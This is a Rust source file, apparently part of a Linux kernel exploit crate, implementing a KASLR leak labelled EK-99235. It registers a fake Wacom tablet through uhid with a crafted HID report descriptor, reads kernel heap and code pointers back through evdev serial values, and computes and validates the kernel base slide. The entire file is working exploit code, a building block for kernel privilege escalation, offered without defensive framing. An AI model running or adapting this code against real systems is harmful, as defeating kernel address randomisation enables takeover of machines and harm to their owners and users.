// SPDX-License-Identifier: MPL-2.0
//! Own KASLR leak for EK-99235.  It uses only this crate's evdev/hid/uhid
//! userspace helpers and the public Wacom report path; no external engine,
//! executable or chain profile is consulted.  Link addresses are supplied
//! by the caller from the full symbol table or /proc/kallsyms.

use crate::evdev;
use crate::hid;
use crate::uhid::{self, Event};
use std::fs::File;
use std::io;
use std::thread::sleep;
use std::time::{Duration, Instant};

pub const WACOM_VID: u32 = 0x056a;

pub struct Anchor {
    pub fd: File,
    pub evfd: File,
}

impl Anchor {
    pub fn close(mut self) {
        let _ = uhid::send(&mut self.fd, &Event::destroy());
    }
}

fn pump_until_start(fd: &mut File, timeout: Duration) -> io::Result<()> {
    let deadline = Instant::now() + timeout;
    loop {
        if let Some(ev) = uhid::try_read(fd)? {
            match ev.kind() {
                uhid::UHID_START => return Ok(()),
                uhid::UHID_GET_REPORT => {
                    let _ = uhid::send(fd, &Event::get_report_reply(ev.id()));
                }
                uhid::UHID_SET_REPORT => {
                    let _ = uhid::send(fd, &Event::set_report_reply(ev.id()));
                }
                _ => {}
            }
        }
        if Instant::now() >= deadline {
            return Err(io::Error::new(io::ErrorKind::TimedOut, "uhid probe did not reach UHID_START"));
        }
        sleep(Duration::from_millis(5));
    }
}

fn probe_multi(indices: &[u16]) -> io::Result<Anchor> {
    let before = evdev::list_events();
    let mut fd = uhid::open()?;
    let desc = hid::leak_multi_descriptor(indices);
    let product = 0x2200u32 + indices[0] as u32;
    let create = Event::create2("wacom-multi", "", "wacom-multi", &desc,
        uhid::BUS_USB, WACOM_VID, product, 0, 0);
    uhid::send(&mut fd, &create)?;
    let node = evdev::find_new_event(&before, Duration::from_millis(3000)).ok_or_else(|| {
        io::Error::new(io::ErrorKind::NotFound, "no evdev node appeared for the multi anchor")
    })?;
    let evfd = evdev::open_event(&node)?;
    pump_until_start(&mut fd, Duration::from_millis(3000))?;
    Ok(Anchor { fd, evfd })
}

fn multi_read_word(a: &mut Anchor, report_id: u8, timeout: Duration) -> io::Result<u32> {
    let payload = [report_id, 0x01, 0x00, 0x00, 0x00, 0x00];
    uhid::send(&mut a.fd, &Event::input2(&payload, payload.len()))?;
    evdev::read_serial_or_zero(&mut a.evfd, timeout).ok_or_else(|| {
        io::Error::new(io::ErrorKind::TimedOut, format!("no event for report {report_id}"))
    })
}

fn multi_reset(a: &mut Anchor) {
    let payload = [1u8, 0x00, 0x00, 0x00, 0x00, 0x00];
    let _ = uhid::send(&mut a.fd, &Event::input2(&payload, payload.len()));
    let _ = evdev::read_any(&mut a.evfd, Duration::from_millis(25));
}

fn multi_read_word_checked(a: &mut Anchor, target_id: u8, heartbeat_id: u8, timeout: Duration) -> io::Result<u32> {
    match multi_read_word(a, target_id, timeout) {
        Ok(v) => { multi_reset(a); Ok(v) }
        Err(first) => {
            multi_reset(a);
            match multi_read_word(a, heartbeat_id, timeout) {
                Ok(_) => {
                    multi_reset(a);
                    match multi_read_word(a, target_id, timeout) {
                        Ok(v) => { multi_reset(a); Ok(v) }
                        Err(_) => { multi_reset(a); Ok(0) }
                    }
                }
                Err(_) => Err(first),
            }
        }
    }
}

fn canonical_text(v: u64) -> bool { v != 0 && (v >> 48) == 0xffff }

/// Return (slide, uhid base, worker function pointer).  wq_off is the offset
/// of uhid->waitq.head.next, base_off the write base of the driver's serial
/// loop and worker_off the offset of uhid->worker.func.
pub fn kaslr_slide(link: u64, wq_off: u64, base_off: u64, worker_off: u64) -> io::Result<(u64, u64, u64)> {
    let wq = wq_off;
    let base = base_off;
    let wq_idx = ((wq.wrapping_sub(base)) / 4) as u16;
    let worker_idx = ((worker_off.wrapping_add(0x18).wrapping_sub(base)) / 4) as u16;
    let indices: Vec<u16> = vec![wq_idx, wq_idx.wrapping_add(1), worker_idx, worker_idx.wrapping_add(1)];
    let rid = |want: u16| -> io::Result<u8> {
        indices.iter().position(|&x| x == want).map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let hb_id = rid(worker_idx)?;
    let mut last = io::Error::new(io::ErrorKind::Other, "no leak attempt");
    for _ in 0..8 {
        let mut a = match probe_multi(&indices) {
            Ok(a) => a,
            Err(e) => { last = e; sleep(Duration::from_millis(120)); continue; }
        };
        let res = (|| -> io::Result<(u64, u64)> {
            let t = Duration::from_millis(100);
            let hlo = multi_read_word_checked(&mut a, rid(wq_idx)?, hb_id, t)?;
            let hhi = multi_read_word_checked(&mut a, rid(wq_idx.wrapping_add(1))?, hb_id, t)?;
            let tlo = multi_read_word_checked(&mut a, rid(worker_idx)?, hb_id, t)?;
            let thi = multi_read_word_checked(&mut a, rid(worker_idx.wrapping_add(1))?, hb_id, t)?;
            Ok((((hhi as u64) << 32) | hlo as u64, ((thi as u64) << 32) | tlo as u64))
        })();
        a.close();
        match res {
            Ok((heap, text)) => {
                let u = heap.wrapping_sub(wq);
                let slide = text.wrapping_sub(link);
                let heap_ok = (heap >> 48) == 0xffff && (heap & 0xfff) == (wq & 0xfff) && (u & 0xfff) == 0;
                let text_ok = canonical_text(text);
                let slide_ok = (slide & 0x1f_ffff) == 0 && slide != 0;
                if heap_ok && text_ok && slide_ok {
                    return Ok((slide, u, text));
                }
                last = io::Error::new(io::ErrorKind::InvalidData,
                    format!("leak validation failed heap=0x{heap:016x} text=0x{text:016x} slide=0x{slide:x}"));
            }
            Err(e) => last = e,
        }
        sleep(Duration::from_millis(120));
    }
    Err(last)
}
